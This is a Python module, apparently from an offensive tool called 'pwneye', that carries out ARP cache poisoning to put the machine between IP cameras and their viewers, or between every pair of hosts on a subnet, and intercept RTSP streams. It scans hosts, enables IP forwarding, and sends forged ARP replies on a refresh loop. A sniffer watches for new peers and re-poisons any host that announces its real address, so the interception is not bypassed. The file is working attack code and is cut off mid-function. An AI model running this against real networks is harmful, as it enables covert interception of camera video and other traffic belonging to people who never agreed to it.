from __future__ import annotations

import ipaddress
import os
import re
import socket
import subprocess
import sys
import threading
import time

from dataclasses import dataclass
from typing import Callable, Iterable

from scapy.all import ARP, AsyncSniffer, Ether, IP, TCP, conf, get_if_hwaddr, sendp, srp, srp1

from pwneye.core.network import interfaces as netifaces
from pwneye.core.network.scapy_compat import ensure_bpf_recursion_safe


class ArpError(RuntimeError):
    """Raised when ARP interception cannot be prepared or performed."""


@dataclass(frozen=True)
class ArpInterface:
    name: str
    ipv4: str
    prefixlen: int
    mac: str
    subnet: ipaddress.IPv4Network


@dataclass(frozen=True)
class ArpPoisonEntry:
    interface: str
    target_ip: str
    target_mac: str
    claimed_ip: str
    claimed_mac: str


@dataclass(frozen=True)
class ForwardingState:
    platform: str
    previous: str


def check_privileges() -> None:
    """
    Verify that the process has permission to craft raw ARP packets.
    """
    if sys.platform.startswith("win") or sys.platform not in ("darwin", "linux", "linux2"):
        raise ArpError(f"RTSP interception is not supported on this platform ({sys.platform})")

    if hasattr(os, "geteuid") and os.geteuid() != 0:
        raise ArpError(
            "RTSP interception requires root privileges (CAP_NET_RAW); run pwneye with sudo"
        )


def resolve_ipv4(value: str) -> str:
    """
    Resolve an IP address or hostname to a single IPv4 address.
    """
    candidate = str(value).strip()
    try:
        return str(ipaddress.IPv4Address(candidate))
    except ValueError:
        pass

    try:
        infos = socket.getaddrinfo(candidate, None, socket.AF_INET, socket.SOCK_STREAM)
    except socket.gaierror as exc:
        raise ArpError(f"Unable to resolve IPv4 address for {candidate}") from exc

    addresses = []
    for info in infos:
        address = info[4][0]
        if address not in addresses:
            addresses.append(address)

    if not addresses:
        raise ArpError(f"Unable to resolve IPv4 address for {candidate}")

    return addresses[0]


def _get_mac_address(name: str) -> str | None:
    try:
        mac = get_if_hwaddr(name)
        if _is_usable_mac(mac):
            return mac.lower()
    except Exception:
        pass

    # Fallback for platforms where Scapy cannot read the hardware address.
    try:
        if sys.platform == "darwin":
            output = subprocess.check_output(
                ["ifconfig", name], text=True, stderr=subprocess.DEVNULL
            )
            match = re.search(r"\bether\s+([0-9a-fA-F:]{17})", output)
            if match and _is_usable_mac(match.group(1)):
                return match.group(1).lower()

        if sys.platform.startswith("linux"):
            path = f"/sys/class/net/{name}/address"
            with open(path, "r", encoding="utf-8") as handle:
                mac = handle.read().strip()
            if _is_usable_mac(mac):
                return mac.lower()
    except Exception:
        pass

    return None


def _normalize_mac(value: str | None) -> str | None:
    if not value:
        return None
    parts = value.strip().split(":")
    if len(parts) != 6:
        return None
    try:
        normalized = ":".join(f"{int(part, 16):02x}" for part in parts)
    except ValueError:
        return None
    if not _is_usable_mac(normalized):
        return None
    return normalized


def _is_usable_mac(value: str | None) -> bool:
    if not value:
        return False
    normalized = value.strip().lower()
    return bool(re.fullmatch(r"[0-9a-f]{2}(?::[0-9a-f]{2}){5}", normalized)) and normalized != "00:00:00:00:00:00"


def lookup_neighbor_mac(ip: str, interface_name: str | None = None) -> str | None:
    """
    Look up an IPv4 neighbor MAC in the operating system ARP/neighbor cache.
    """
    if sys.platform == "darwin":
        try:
            result = subprocess.run(
                ["arp", "-an"],
                capture_output=True,
                text=True,
                timeout=2,
                check=False,
            )
        except (OSError, subprocess.TimeoutExpired):
            return None

        for line in result.stdout.splitlines():
            match = re.search(
                r"\((?P<ip>[0-9.]+)\)\s+at\s+(?P<mac>[0-9a-fA-F:]+)(?P<rest>.*)",
                line,
            )
            if match is None or match.group("ip") != ip:
                continue
            if interface_name and " on " in match.group("rest"):
                if f" on {interface_name}" not in match.group("rest"):
                    continue
            normalized = _normalize_mac(match.group("mac"))
            if normalized:
                return normalized
        return None

    if sys.platform.startswith("linux"):
        try:
            with open("/proc/net/arp", "r", encoding="utf-8") as handle:
                lines = handle.read().splitlines()
        except OSError:
            return None

        for line in lines[1:]:
            columns = line.split()
            if len(columns) < 6 or columns[0] != ip:
                continue
            try:
                flags = int(columns[2], 16)
            except ValueError:
                continue
            if not (flags & 0x2):
                continue
            if interface_name and columns[5] != interface_name:
                continue
            normalized = _normalize_mac(columns[3])
            if normalized:
                return normalized
        return None

    return None


def _build_interface(selection: netifaces.InterfaceSelection) -> ArpInterface:
    if not selection.ipv4:
        raise ArpError(f"Unable to resolve the IPv4 address for interface {selection.name}")

    if selection.prefixlen is None:
        raise ArpError(
            f"Unable to resolve the IPv4 subnet for interface {selection.name}"
        )

    try:
        subnet = ipaddress.IPv4Interface(
            f"{selection.ipv4}/{selection.prefixlen}"
        ).network
    except ValueError as exc:
        raise ArpError(
            f"Invalid network configuration for interface {selection.name}"
        ) from exc

    mac = _get_mac_address(selection.name)
    if mac is None:
        raise ArpError(
            f"Unable to resolve the MAC address for interface {selection.name}"
        )

    return ArpInterface(
        name=selection.name,
        ipv4=selection.ipv4,
        prefixlen=selection.prefixlen,
        mac=mac,
        subnet=subnet,
    )


def resolve_interfaces(
    interface_arg: str | None,
    target_ip: str | None = None,
) -> list[ArpInterface]:
    """
    Resolve the network interface(s) to use for ARP interception.

    When target_ip is given, with "all" every configured interface whose
    subnet contains the target is returned, and with no value the interface
    whose subnet contains the target is preferred (falling back to the default
    outbound interface). When target_ip is None (whole-network interception),
    "all" returns every configured IPv4 interface, an explicit interface is
    returned as-is, and the default outbound interface is used otherwise.
    """
    if target_ip is None:
        if interface_arg and str(interface_arg).strip().lower() == "all":
            selections = netifaces.list_discovery_interfaces()
            if not selections:
                raise ArpError("No configured IPv4 network interfaces are available")
            interfaces = []
            for selection in selections:
                try:
                    interfaces.append(_build_interface(selection))
                except ArpError:
                    continue
            if not interfaces:
                raise ArpError("No configured IPv4 network interfaces are available")
            return interfaces

        if interface_arg:
            selection = netifaces.resolve_interface_selection(str(interface_arg))
            if selection.ipv4 is None:
                raise ArpError(
                    f"Unable to resolve the IPv4 address for network interface {interface_arg}"
                )
            return [_build_interface(selection)]

        default = netifaces.get_default_interface()
        if default.ipv4 is not None:
            try:
                return [_build_interface(default)]
            except ArpError:
                pass
        for selection in netifaces.list_discovery_interfaces():
            try:
                return [_build_interface(selection)]
            except ArpError:
                continue
        raise ArpError("Unable to determine a default IPv4 network interface")

    target = ipaddress.IPv4Address(target_ip)

    if interface_arg and str(interface_arg).strip().lower() == "all":
        selections = netifaces.list_discovery_interfaces()
        if not selections:
            raise ArpError("No configured IPv4 network interfaces are available")
        interfaces = []
        for selection in selections:
            try:
                interface = _build_interface(selection)
            except ArpError:
                continue
            if target in interface.subnet:
                interfaces.append(interface)
        if not interfaces:
            raise ArpError(
                f"The target {target} is not on-link on any configured IPv4 interface"
            )
        return interfaces

    if interface_arg:
        selection = netifaces.resolve_interface_selection(str(interface_arg))
        if selection.ipv4 is None:
            raise ArpError(
                f"Unable to resolve the IPv4 address for network interface {interface_arg}"
            )
        interface = _build_interface(selection)
        if target not in interface.subnet:
            raise ArpError(
                f"The target {target} is not on-link on interface {interface.name}"
            )
        return [interface]

    selections = netifaces.list_discovery_interfaces()
    for selection in selections:
        try:
            interface = _build_interface(selection)
        except ArpError:
            continue
        if target in interface.subnet:
            return [interface]

    default = netifaces.get_default_interface()
    if default.ipv4 is None:
        raise ArpError("Unable to determine a default IPv4 network interface")
    try:
        interface = _build_interface(default)
    except ArpError as exc:
        raise ArpError(str(exc)) from exc
    if target not in interface.subnet:
        raise ArpError(
            f"The target {target} is not on-link on interface {interface.name}"
        )
    return [interface]


def find_interface_for_ip(
    interfaces: Iterable[ArpInterface],
    ip: str,
) -> ArpInterface | None:
    address = ipaddress.IPv4Address(ip)
    for interface in interfaces:
        if address in interface.subnet:
            return interface
    return None


def default_gateway_ip() -> str | None:
    """
    Return the default IPv4 gateway from Scapy's routing table when available.
    """
    try:
        _iface, _source, gateway = conf.route.route("0.0.0.0")
    except Exception:
        return None
    candidate = str(gateway or "").strip()
    if not candidate or candidate == "0.0.0.0":
        return None
    return candidate


def discover_hosts(
    interface: ArpInterface,
    timeout: float = 1.5,
) -> dict[str, str]:
    """
    Discover live IPv4 hosts on an interface subnet using ARP requests.
    """
    ensure_bpf_recursion_safe()
    try:
        answered, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=str(interface.subnet)),
            iface=interface.name,
            timeout=timeout,
            verbose=False,
            chainCC=True,
        )
    except Exception as exc:
        raise ArpError(
            f"ARP scan failed on interface {interface.name}: {exc}"
        ) from exc

    hosts: dict[str, str] = {}
    for _, response in answered:
        arp_layer = response.getlayer(ARP)
        ether_layer = response.getlayer(Ether)
        if arp_layer is None:
            continue

        host_ip = str(arp_layer.psrc)
        host_mac = str(getattr(ether_layer, "src", "") or getattr(arp_layer, "hwsrc", "")).lower()
        if not _is_usable_mac(host_mac):
            continue
        if host_ip == interface.ipv4 or host_mac == interface.mac.lower():
            continue

        hosts[host_ip] = host_mac

    return hosts


def resolve_mac(
    interface: ArpInterface,
    ip: str,
    timeout: float = 1.5,
    attempts: int = 3,
) -> str:
    """
    Resolve the MAC address associated with an IPv4 address on a local subnet.
    """
    ensure_bpf_recursion_safe()
    if ip == interface.ipv4:
        return interface.mac

    cached = lookup_neighbor_mac(ip, interface.name)
    if cached:
        return cached

    for attempt in range(max(1, attempts)):
        try:
            response = srp1(
                Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                iface=interface.name,
                timeout=timeout,
                verbose=False,
                chainCC=True,
            )
        except Exception as exc:
            if attempt == attempts - 1:
                raise ArpError(
                    f"Unable to resolve the MAC address for {ip} on {interface.name}: {exc}"
                ) from exc
            response = None

        if response is not None:
            arp_layer = response.getlayer(ARP)
            ether_layer = response.getlayer(Ether)
            mac = str(
                getattr(ether_layer, "src", "") or getattr(arp_layer, "hwsrc", "")
            ).lower()
            normalized = _normalize_mac(mac)
            if normalized:
                return normalized

    # One last cache check in case another process populated the neighbor table
    # while the probes were in flight.
    cached = lookup_neighbor_mac(ip, interface.name)
    if cached:
        return cached

    raise ArpError(f"Unable to resolve the MAC address for {ip} on {interface.name}")


def enable_ip_forwarding() -> ForwardingState:
    """
    Enable IPv4 forwarding and return the previous state for restoration.
    """
    if sys.platform == "darwin":
        try:
            result = subprocess.run(
                ["sysctl", "-n", "net.inet.ip.forwarding"],
                capture_output=True,
                text=True,
                check=True,
            )
            previous = result.stdout.strip() or "0"
            if previous != "1":
                subprocess.run(
                    ["sysctl", "-w", "net.inet.ip.forwarding=1"],
                    capture_output=True,
                    text=True,
                    check=True,
                )
        except (OSError, subprocess.CalledProcessError) as exc:
            raise ArpError("Unable to enable IPv4 forwarding via sysctl") from exc
        return ForwardingState(platform="darwin", previous=previous)

    if sys.platform.startswith("linux"):
        path = "/proc/sys/net/ipv4/ip_forward"
        try:
            with open(path, "r", encoding="utf-8") as handle:
                previous = handle.read().strip() or "0"
            if previous != "1":
                with open(path, "w", encoding="utf-8") as handle:
                    handle.write("1\n")
        except OSError as exc:
            raise ArpError("Unable to enable IPv4 forwarding via /proc") from exc
        return ForwardingState(platform="linux", previous=previous)

    raise ArpError(f"IPv4 forwarding control is not supported on {sys.platform}")


def restore_ip_forwarding(state: ForwardingState | None) -> None:
    if state is None or state.previous == "1":
        return

    try:
        if state.platform == "darwin":
            subprocess.run(
                ["sysctl", "-w", f"net.inet.ip.forwarding={state.previous}"],
                capture_output=True,
                text=True,
                check=False,
            )
        elif state.platform == "linux":
            with open("/proc/sys/net/ipv4/ip_forward", "w", encoding="utf-8") as handle:
                handle.write(f"{state.previous}\n")
    except OSError:
        pass


class ArpSpoofer:
    """
    Full-duplex ARP cache poisoning with periodic refresh and guaranteed restore.
    """

    def __init__(
        self,
        interfaces: Iterable[ArpInterface],
        *,
        refresh_interval: float = 0.5,
        on_new_host: Callable[[str, str], None] | None = None,
    ) -> None:
        self.interfaces = list(interfaces)
        if not self.interfaces:
            raise ArpError("No interfaces were provided for ARP spoofing")
        self._by_name = {interface.name: interface for interface in self.interfaces}
        self.refresh_interval = max(0.1, float(refresh_interval))
        self.on_new_host = on_new_host
        self._lock = threading.RLock()
        self._entries: set[ArpPoisonEntry] = set()
        self._known_macs: dict[str, str] = {}
        self._stop_event = threading.Event()
        self._thread: threading.Thread | None = None
        self._watcher: AsyncSniffer | None = None
        self._watch_camera_ip: str | None = None
        self._watch_camera_mac: str | None = None
        self._watch_viewer_ip: str | None = None
        self._watch_viewer_mac: str | None = None
        self._watch_excluded_ips: set[str] = set()
        self._watch_network: bool = False
        self._watch_interface: str | None = None
        self._last_error: str | None = None

    @property
    def interface_names(self) -> list[str]:
        return [interface.name for interface in self.interfaces]

    @property
    def last_error(self) -> str | None:
        with self._lock:
            return self._last_error

    def interface_for(self, ip: str) -> ArpInterface | None:
        return find_interface_for_ip(self.interfaces, ip)

    def _remember_entries(self, entries: Iterable[ArpPoisonEntry]) -> None:
        for entry in entries:
            if _is_usable_mac(entry.target_mac):
                self._known_macs[entry.target_ip] = entry.target_mac.lower()
            if _is_usable_mac(entry.claimed_mac):
                self._known_macs[entry.claimed_ip] = entry.claimed_mac.lower()

    def set_entries(self, entries: Iterable[ArpPoisonEntry]) -> None:
        new_entries = set(entries)
        with self._lock:
            old_entries = set(self._entries)
            self._entries = new_entries
            self._remember_entries(new_entries)
        removed = old_entries - new_entries
        # Send the new poisoned mappings first and never block the caller on
        # restoring unrelated hosts: focusing happens while an RTSP session is
        # live, and a multi-second delay there can make the viewer time out.
        if new_entries:
            self._send_entries(new_entries)
            self._send_entries(new_entries)
        if removed:
            threading.Thread(
                target=self._restore_entries,
                args=(list(removed),),
                kwargs={"repeats": 1, "include_forged_source": False},
                name="pwneye-arp-restore-removed",
                daemon=True,
            ).start()

    def add_entries(self, entries: Iterable[ArpPoisonEntry], *, send: bool = True) -> list[ArpPoisonEntry]:
        added: list[ArpPoisonEntry] = []
        with self._lock:
            for entry in entries:
                self._remember_entries([entry])
                if entry not in self._entries:
                    self._entries.add(entry)
                    added.append(entry)
        if send and added:
            self._send_entries(added)
        return added

    def start(self) -> None:
        if self._thread is not None and self._thread.is_alive():
            return
        self._stop_event.clear()
        self._send_entries(self.snapshot())
        self._thread = threading.Thread(target=self._refresh_loop, name="pwneye-arp-spoofer", daemon=True)
        self._thread.start()

    def stop(self) -> None:
        self._stop_event.set()
        if self._thread is not None:
            self._thread.join(timeout=2.0)
            self._thread = None
        self.stop_watcher()

    def snapshot(self) -> list[ArpPoisonEntry]:
        with self._lock:
            return list(self._entries)

    def start_watcher(
        self,
        camera_ip: str,
        camera_mac: str,
        *,
        viewer_ip: str | None = None,
        viewer_mac: str | None = None,
        excluded_ips: Iterable[str] = (),
    ) -> None:
        """
        Answer ARP requests for the camera and poison newly observed viewers.
        """
        ensure_bpf_recursion_safe()
        self._watch_camera_ip = camera_ip
        self._watch_camera_mac = camera_mac
        self._watch_viewer_ip = viewer_ip
        self._watch_viewer_mac = viewer_mac
        self._watch_excluded_ips = {str(ip) for ip in excluded_ips if ip}
        if self._watcher is not None:
            return

        interface = self.interface_for(camera_ip)
        if interface is None:
            return

        try:
            self._watcher = AsyncSniffer(
                iface=interface.name,
                filter="arp",
                prn=self._handle_arp_packet,
                store=False,
            )
            self._watcher.start()
        except Exception as exc:
            self._watcher = None
            raise ArpError(f"Unable to watch ARP traffic on {interface.name}: {exc}") from exc

    def start_network_watcher(
        self,
        interface: ArpInterface,
        hosts: dict[str, str] | None = None,
        *,
        excluded_ips: Iterable[str] = (),
    ) -> None:
        """
        Answer ARP requests for any local peer and poison newly observed host
        pairs, used when no single camera target is selected.
        """
        ensure_bpf_recursion_safe()
        self._watch_network = True
        self._watch_interface = interface.name
        self._watch_camera_ip = None
        self._watch_camera_mac = None
        self._watch_viewer_ip = None
        self._watch_viewer_mac = None
        self._watch_excluded_ips = {str(ip) for ip in excluded_ips if ip}
        if hosts:
            with self._lock:
                for host_ip, host_mac in hosts.items():
                    if host_ip and _is_usable_mac(host_mac):
                        self._known_macs[host_ip] = host_mac.lower()
        if self._watcher is not None:
            return

        try:
            self._watcher = AsyncSniffer(
                iface=interface.name,
                filter="arp",
                prn=self._handle_arp_packet,
                store=False,
            )
            self._watcher.start()
        except Exception as exc:
            self._watcher = None
            raise ArpError(f"Unable to watch ARP traffic on {interface.name}: {exc}") from exc

    def retarget_watcher(self, viewer_ip: str | None, viewer_mac: str | None) -> None:
        """
        Keep the ARP watcher running but narrow/generalize it to a viewer.
        """
        if self._watch_network:
            return
        self._watch_viewer_ip = viewer_ip
        self._watch_viewer_mac = viewer_mac

    def stop_watcher(self) -> None:
        self._watch_camera_ip = None
        self._watch_camera_mac = None
        self._watch_viewer_ip = None
        self._watch_viewer_mac = None
        self._watch_excluded_ips = set()
        self._watch_network = False
        self._watch_interface = None
        watcher = self._watcher
        self._watcher = None
        if watcher is not None:
            try:
                watcher.stop()
            except Exception:
                pass

    def _traffic_still_via_interface(
        self,
        entries: list[ArpPoisonEntry],
        camera_ip: str,
        timeout: float = 0.4,
    ) -> bool:
        """
        Return True when camera/viewer IP packets are still arriving at our
        interface MAC after restoration, meaning a peer ignored the ARP fix.
        """
        ensure_bpf_recursion_safe()
        peers_by_interface: dict[str, set[str]] = {}
        for entry in entries:
            if entry.claimed_ip == camera_ip:
                peer = entry.target_ip
            elif entry.target_ip == camera_ip:
                peer = entry.claimed_ip
            else:
                continue
            peers_by_interface.setdefault(entry.interface, set()).add(peer)
        if not peers_by_interface:
            return False

        seen = False
        sniffers: list[tuple[AsyncSniffer, str, set[str]]] = []
        for interface_name, peers in peers_by_interface.items():
            interface = self._by_name.get(interface_name)
            if interface is None:
                continue
            own_mac = interface.mac.lower()

            def handle(packet, _own_mac=own_mac, _peers=peers) -> None:
                nonlocal seen
                try:
                    ether = packet.getlayer(Ether)
                    ip_layer = packet.getlayer(IP)
                    if ether is None or ip_layer is None:
                        return
                    if str(ether.dst).lower() != _own_mac:
                        return
                    endpoints = {str(ip_layer.src), str(ip_layer.dst)}
                    if camera_ip in endpoints and endpoints & _peers:
                        seen = True
                except Exception:
                    pass

            try:
                sniffer = AsyncSniffer(
                    iface=interface_name,
                    filter=f"host {camera_ip}",
                    prn=handle,
                    store=False,
                )
                sniffer.start()
                sniffers.append((sniffer, interface_name, peers))
            except Exception:
                continue
        if not sniffers:
            return False
        time.sleep(timeout)
        for sniffer, _name, _peers in sniffers:
            try:
                sniffer.stop()
            except Exception:
                pass
        return seen

    def restore_all(
        self,
        *,
        linger_seconds: float = 2.0,
        camera_ip: str | None = None,
        confirm_timeout: float = 15.0,
    ) -> bool:
        """
        Restore correct ARP mappings while IPv4 forwarding remains active,
        waiting up to confirm_timeout for peers to stop routing via our MAC.
        Returns False on timeout so the caller can still restore forwarding
        and stop instead of leaving it enabled indefinitely.
        """
        self.stop()
        entries = self.snapshot()
        if not entries:
            with self._lock:
                self._entries.clear()
            return True
        # Keep re-sending valid ARP mappings while IPv4 forwarding is still
        # enabled, giving clients time to refresh their caches before the
        # MITM path is torn down.
        deadline = time.monotonic() + max(0.0, float(linger_seconds))
        while True:
            self._restore_entries(entries, repeats=1)
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            time.sleep(min(0.25, remaining))

        safe = True
        if camera_ip:
            confirm_deadline = time.monotonic() + max(0.0, float(confirm_timeout))
            while True:
                if not self._traffic_still_via_interface(entries, camera_ip):
                    safe = True
                    break
                if time.monotonic() >= confirm_deadline:
                    safe = False
                    break
                self._restore_entries(entries, repeats=1)
        with self._lock:
            self._entries.clear()
        return safe

    def _refresh_loop(self) -> None:
        while not self._stop_event.wait(self.refresh_interval):
            self._send_entries(self.snapshot())

    @staticmethod
    def _build_poison_packet(interface: ArpInterface, entry: ArpPoisonEntry):
        return (
            Ether(src=interface.mac, dst=entry.target_mac)
            / ARP(
                op=2,
                hwsrc=interface.mac,
                psrc=entry.claimed_ip,
                hwdst=entry.target_mac,
                pdst=entry.target_ip,
            )
        )

    def _send_entries(self, entries: Iterable[ArpPoisonEntry]) -> None:
        entry_list = list(entries)
        if not entry_list:
            return
        if len(entry_list) <= 8:
            # Keep small sends compatible with single-packet callbacks/tests.
            for entry in entry_list:
                self._send_poison(entry)
            return
        by_interface: dict[str, list] = {}
        for entry in entry_list:
            interface = self._by_name.get(entry.interface)
            if interface is None:
                continue
            by_interface.setdefault(entry.interface, []).append(
                self._build_poison_packet(interface, entry)
            )
        for interface_name, packets in by_interface.items():
            if not packets:
                continue
            try:
                sendp(packets, iface=interface_name, verbose=False)
            except Exception as exc:
                with self._lock:
                    self._last_error = str(exc)

    def _send_poison(self, entry: ArpPoisonEntry) -> None:
        interface = self._by_name.get(entry.interface)
        if interface is None:
            return
        packet = self._build_poison_packet(interface, entry)
        try:
            sendp(packet, iface=entry.interface, verbose=False)
        except Exception as exc:
            with self._lock:
                self._last_error = str(exc)

    @staticmethod
    def _restore_packets_for_entry(
        entry: ArpPoisonEntry,
        interface: ArpInterface | None,
        *,
        repeats: int,
        include_forged_source: bool,
    ) -> list:
        link_source = interface.mac if interface is not None else entry.claimed_mac
        variants = [
            # Unicast ARP reply with the legitimate mapping.
            Ether(src=link_source, dst=entry.target_mac)
            / ARP(
                op=2,
                hwsrc=entry.claimed_mac,
                psrc=entry.claimed_ip,
                hwdst=entry.target_mac,
                pdst=entry.target_ip,
            ),
            # Unicast ARP request: some clients refresh existing entries
            # from requests but ignore unsolicited replies.
            Ether(src=link_source, dst=entry.target_mac)
            / ARP(
                op=1,
                hwsrc=entry.claimed_mac,
                psrc=entry.claimed_ip,
                hwdst=entry.target_mac,
                pdst=entry.target_ip,
            ),
            # Broadcast gratuitous reply.
            Ether(src=link_source, dst="ff:ff:ff:ff:ff:ff")
            / ARP(
                op=2,
                hwsrc=entry.claimed_mac,
                psrc=entry.claimed_ip,
                hwdst="ff:ff:ff:ff:ff:ff",
                pdst=entry.claimed_ip,
            ),
            # Broadcast probe targeted at the peer.
            Ether(src=link_source, dst="ff:ff:ff:ff:ff:ff")
            / ARP(
                op=1,
                hwsrc=entry.claimed_mac,
                psrc=entry.claimed_ip,
                hwdst="00:00:00:00:00:00",
                pdst=entry.target_ip,
            ),
        ]
        if include_forged_source and link_source != entry.claimed_mac:
            # Clients that validate Ethernet source == ARP sender MAC,
            # using targeted unicast only (never broadcast spoofed source
            # frames, which can confuse AP/switch MAC learning tables).
            variants.extend(
                [
                    Ether(src=entry.claimed_mac, dst=entry.target_mac)
                    / ARP(
                        op=2,
                        hwsrc=entry.claimed_mac,
                        psrc=entry.claimed_ip,
                        hwdst=entry.target_mac,
                        pdst=entry.target_ip,
                    ),
                    Ether(src=entry.claimed_mac, dst=entry.target_mac)
                    / ARP(
                        op=1,
                        hwsrc=entry.claimed_mac,
                        psrc=entry.claimed_ip,
                        hwdst=entry.target_mac,
                        pdst=entry.target_ip,
                    ),
                ]
            )
        packets = []
        for _ in range(max(1, repeats)):
            packets.extend(variants)
        return packets

    def _restore_entries(
        self,
        entries: Iterable[ArpPoisonEntry],
        *,
        repeats: int = 4,
        include_forged_source: bool = True,
    ) -> None:
        entry_list = list(entries)
        if not entry_list:
            return
        if len(entry_list) <= 8:
            # Preserve per-packet sendp calls for small restoration sets.
            for entry in entry_list:
                interface = self._by_name.get(entry.interface)
                for packet in self._restore_packets_for_entry(
                    entry,
                    interface,
                    repeats=repeats,
                    include_forged_source=include_forged_source,
                ):
                    try:
                        sendp(packet, iface=entry.interface, verbose=False)
                    except Exception as exc:
                        with self._lock:
                            self._last_error = str(exc)
            return
        by_interface: dict[str, list] = {}
        for entry in entry_list:
            interface = self._by_name.get(entry.interface)
            by_interface.setdefault(entry.interface, []).extend(
                self._restore_packets_for_entry(
                    entry,
                    interface,
                    repeats=repeats,
                    include_forged_source=include_forged_source,
                )
            )
        for interface_name, packets in by_interface.items():
            if not packets:
                continue
            try:
                sendp(packets, iface=interface_name, verbose=False)
            except Exception as exc:
                with self._lock:
                    self._last_error = str(exc)

    def _handle_network_arp_packet(self, packet) -> None:
        """
        Whole-network ARP watcher: keep pairwise poisoning alive and answer
        requests for local peers with the interception station MAC.
        """
        if ARP not in packet:
            return
        arp_layer = packet.getlayer(ARP)
        if arp_layer is None:
            return
        sender_ip = str(arp_layer.psrc)
        ether_layer = packet.getlayer(Ether)
        sender_mac = str(
            getattr(ether_layer, "src", "") or getattr(arp_layer, "hwsrc", "")
        ).lower()
        if not _is_usable_mac(sender_mac):
            return
        own_macs = {interface.mac.lower() for interface in self.interfaces}
        if sender_mac in own_macs:
            return
        if sender_ip in ("", "0.0.0.0") or sender_ip in self._watch_excluded_ips:
            return
        interface = self.interface_for(sender_ip)
        if interface is None or sender_ip == interface.ipv4:
            return
        if self._watch_interface and interface.name != self._watch_interface:
            return
        if sender_mac == interface.mac.lower():
            return

        operation = int(arp_layer.op)
        if operation == 2:
            with self._lock:
                known_sender = self._known_macs.get(sender_ip)
                self._known_macs[sender_ip] = sender_mac
            if known_sender is None and self.on_new_host is not None:
                self.on_new_host(sender_ip, sender_mac)
            # A host announced its real MAC; re-assert any poisoned mappings
            # that target it so its cache does not bypass the MITM.
            entries = [
                entry
                for entry in self.snapshot()
                if entry.target_ip == sender_ip
                and entry.interface == interface.name
            ]
            if entries:
                self._send_entries(entries)
                self._send_entries(entries)
            return
        if operation != 1:
            return

        requested_ip = str(arp_layer.pdst)
        if (
            not requested_ip
            or requested_ip in ("0.0.0.0", sender_ip)
            or requested_ip in self._watch_excluded_ips
            or requested_ip == interface.ipv4
        ):
            return
        if ipaddress.IPv4Address(requested_ip) not in interface.subnet:
            return

        with self._lock:
            known_sender = self._known_macs.get(sender_ip)
            self._known_macs[sender_ip] = sender_mac
            requested_mac = self._known_macs.get(requested_ip)

        if requested_mac is None:
            requested_mac = lookup_neighbor_mac(requested_ip, interface.name)
            if not requested_mac:
                try:
                    requested_mac = resolve_mac(
                        interface,
                        requested_ip,
                        timeout=0.5,
                        attempts=1,
                    )
                except ArpError:
                    requested_mac = None
        if requested_mac:
            with self._lock:
                self._known_macs[requested_ip] = requested_mac

        if known_sender is None and self.on_new_host is not None:
            self.on_new_host(sender_ip, sender_mac)

        if not requested_mac:
            return

        requested_interface = self.interface_for(requested_ip)
        if requested_interface is None or requested_interface.name != interface.name:
            return
        entries = [
            ArpPoisonEntry(
                interface.name, sender_ip, sender_mac,
                requested_ip, requested_mac,
            ),
            ArpPoisonEntry(
                interface.name, requested_ip, requested_mac,
                sender_ip, sender_mac,
            ),
        ]
        self.add_entries(entries, send=False)
        self._send_entries(entries)
        self._send_entries(entries)

    def _handle_arp_packet(self, packet) -> None:
        if self._watch_network:
            try:
                self._handle_network_arp_packet(packet)
            except Exception:
                pass
            return
        camera_ip = self._watch_camera_ip
        camera_mac = self._watch_camera_mac
        if camera_ip is None or camera_mac is None:
            return
        viewer_ip = self._watch_viewer_ip
        viewer_mac = self._watch_viewer_mac
        try:
            if ARP not in packet:
                return
            arp_layer = packet.getlayer(ARP)
            if arp_layer is None:
                return
            sender_ip = str(arp_layer.psrc)
            if int(arp_layer.op) == 2:
                if sender_ip == camera_ip:
                    camera_iface = self.interface_for(camera_ip)
                    sender_mac = str(arp_layer.hwsrc or "").lower()
                    own_mac = camera_iface.mac.lower() if camera_iface is not None else ""
                    # Only react to real announcements from the camera, not to
                    # our own poison replies (which are also captured on en0).
                    if own_mac and sender_mac and sender_mac != own_mac:
                        entries = [
                            entry
                            for entry in self.snapshot()
                            if entry.claimed_ip == camera_ip
                            and entry.target_ip != camera_ip
                        ]
                        if entries:
                            self._send_entries(entries)
                            self._send_entries(entries)
                return
            if int(arp_layer.op) != 1:
                return

            requested_ip = str(arp_layer.pdst)

            if requested_ip == camera_ip:
                if viewer_ip is not None and sender_ip != viewer_ip:
                    return
                if sender_ip in self._watch_excluded_ips:
                    return
                host_ip = sender_ip
                host_mac = (
                    viewer_mac
                    if viewer_ip is not None and host_ip == viewer_ip and viewer_mac
                    else str(getattr(packet.getlayer(Ether), "src", "") or arp_layer.hwsrc).lower()
                )
                if not _is_usable_mac(host_mac) or host_ip in ("", "0.0.0.0"):
                    return

                interface = self.interface_for(host_ip)
                if interface is None or host_ip == interface.ipv4 or host_ip == camera_ip:
                    return

                entries = [
                    ArpPoisonEntry(interface.name, host_ip, host_mac, camera_ip, camera_mac),
                    ArpPoisonEntry(interface.name, camera_ip, camera_mac, host_ip, host_mac),
                ]
            elif (
                viewer_ip is not None
                and viewer_mac is not None
                and requested_ip == viewer_ip
                and sender_ip == camera_ip
            ):
                interface = self.interface_for(camera_ip)
                if interface is None:
                    return
                host_ip = viewer_ip
                host_mac = viewer_mac
                entries = [
                    ArpPoisonEntry(interface.name, viewer_ip, viewer_mac, camera_ip, camera_mac),
                    ArpPoisonEntry(interface.name, camera_ip, camera_mac, viewer_ip, viewer_mac),
                ]
            elif viewer_ip is None and sender_ip == camera_ip:
                # The camera is resolving a local host; answer immediately so
                # camera-to-viewer responses and media keep flowing via us.
                interface = self.interface_for(camera_ip)
                if interface is None or requested_ip in ("", "0.0.0.0", camera_ip):
                    return
                if requested_ip in self._watch_excluded_ips:
                    return
                host_ip = requested_ip
                host_mac = self._known_macs.get(host_ip)
                if not host_mac:
                    host_mac = lookup_neighbor_mac(host_ip, interface.name)
                if not host_mac:
                    host_interface = self.interface_for(host_ip)
                    if host_interface is not None:
                        try:
                            host_mac = resolve_mac(host_interface, host_ip, timeout=0.8, attempts=1)
                        except ArpError:
                            host_mac = None
                if not host_mac:
                    return
                self._known_macs[host_ip] = host_mac
                entries = [
                    ArpPoisonEntry(interface.name, host_ip, host_mac, camera_ip, camera_mac),
                    ArpPoisonEntry(interface.name, camera_ip, camera_mac, host_ip, host_mac),
                ]
            else:
                return

            added = self.add_entries(entries, send=False)
            # Always answer the request, even if the entries were already
            # tracked: relying only on the periodic refresh would let the
            # camera's direct ARP reply win the race and bypass the MITM.
